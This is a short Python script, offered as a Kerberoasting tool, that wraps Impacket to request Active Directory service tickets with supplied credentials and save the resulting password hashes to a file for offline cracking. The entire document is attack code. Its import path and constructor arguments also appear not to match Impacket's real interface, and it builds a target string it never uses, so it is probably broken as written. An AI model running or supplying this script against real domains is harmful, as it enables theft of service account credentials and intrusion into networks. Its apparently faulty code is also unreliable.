#!/usr/bin/env python3
"""
Perform Kerberoasting using Impacket's GetUserSPNs functionality.
Requires the impacket library to be installed (pip install impacket).
"""

import argparse
from impacket.examples import logger
from impacket.examples.getuserspns import GetUserSPNs

def main():
    parser = argparse.ArgumentParser(
        description="Kerberoasting via Impacket's GetUserSPNs script.")
    parser.add_argument("domain", help="AD domain (e.g., LAB.LOCAL)")
    parser.add_argument("username", help="Username with privileges to query SPNs")
    parser.add_argument("password", help="User's password")
    parser.add_argument("--dc-ip", help="Domain Controller IP", default=None)
    parser.add_argument("-o", "--output", help="File to write extracted hashes",
                        default="hashes.txt")
    args = parser.parse_args()

    # Build the target string required by Impacket (domain/user:password)
    target = f"{args.domain}/{args.username}:{args.password}"

    # Enable verbose logging from Impacket
    logger.init()
    # Instantiate and execute GetUserSPNs
    try:
        get_spns = GetUserSPNs(username=args.username,
                               password=args.password,
                               domain=args.domain,
                               smbconnection=None,
                               outputFileName=args.output,
                               noPass=False,
                               usersFile=None,
                               request=True,
                               save=False,
                               targetDomain=args.domain,
                               dcHost=args.dc_ip)
        get_spns.run()
        print(f"[+] Kerberoasting complete. Hashes saved to {args.output}")
    except Exception as e:
        print(f"[-] Kerberoasting failed: {e}")

if __name__ == "__main__":
    main()
